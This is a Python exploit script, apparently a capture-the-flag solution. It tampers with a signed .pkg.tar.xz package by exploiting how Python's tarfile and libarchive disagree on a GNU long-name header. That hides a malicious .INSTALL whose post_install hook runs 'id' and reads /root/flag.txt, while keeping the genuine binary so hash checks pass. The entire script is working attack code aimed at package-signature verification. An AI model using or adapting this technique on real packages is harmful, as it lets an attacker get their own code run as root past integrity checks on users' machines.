# usage: lpad.py <signed alpha-utils .pkg.tar.xz> <out.pkg.tar.xz>
# Middle copy of usr/bin/alpha-hello named through a GNU 'L' header whose body is "usr/" (size 4)
# with "bin/alpha-hello" in the block padding. tarfile reads the padded block: name
# usr/bin/alpha-hello, a regular file, data skipped. libarchive reads 4 bytes: "usr/", a "regular
# file with trailing slash" = directory with no data, so it parses that data: an evil .INSTALL.
# The genuine alpha-hello is appended again, so first-match and last-match both hash genuine copies.
import io, lzma, sys, tarfile
src, out = sys.argv[1:3]
raw = lzma.decompress(open(src, "rb").read())
t = tarfile.open(fileobj=io.BytesIO(raw)); g = t.getmember("usr/bin/alpha-hello")
good = t.extractfile(g).read()
end = len(raw.rstrip(b"\0")); end += -end % 512; raw = raw[:end]
pad = lambda d: d + b"\0" * (-len(d) % 512)
evil = b"post_install(){ id; cat /root/flag.txt; }\n"
e = tarfile.TarInfo(".INSTALL"); e.size = len(evil); e.mode = 0o644
hidden = e.tobuf(tarfile.USTAR_FORMAT) + pad(evil)
L = tarfile.TarInfo("././@LongLink"); L.type = tarfile.GNUTYPE_LONGNAME; L.size = 4
m = tarfile.TarInfo("x"); m.size = len(hidden); m.mode = 0o755
raw += L.tobuf(tarfile.GNU_FORMAT) + pad(b"usr/bin/alpha-hello\0")
raw += m.tobuf(tarfile.GNU_FORMAT) + hidden
raw += g.tobuf(tarfile.USTAR_FORMAT) + pad(good) + b"\0" * 1024
open(out, "wb").write(lzma.compress(raw, format=lzma.FORMAT_XZ))
